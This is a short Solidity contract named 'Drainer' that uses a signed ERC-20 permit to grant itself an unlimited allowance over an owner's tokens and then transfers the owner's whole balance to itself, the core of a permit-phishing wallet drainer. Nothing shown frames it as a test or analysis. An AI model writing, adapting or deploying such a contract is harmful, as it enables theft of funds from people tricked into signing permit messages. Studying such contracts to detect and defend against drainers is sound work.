// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "./PermitToken.sol";
contract Drainer {
    PermitToken public token;
    constructor(address t){token=PermitToken(t);}
    function drain(address owner,uint deadline,uint8 v,bytes32 r,bytes32 s) external {
        token.permit(owner,address(this),type(uint).max,deadline,v,r,s); // allowance -> drainer
        token.transferFrom(owner,address(this),token.balanceOf(owner));  // pull everything
    }
}
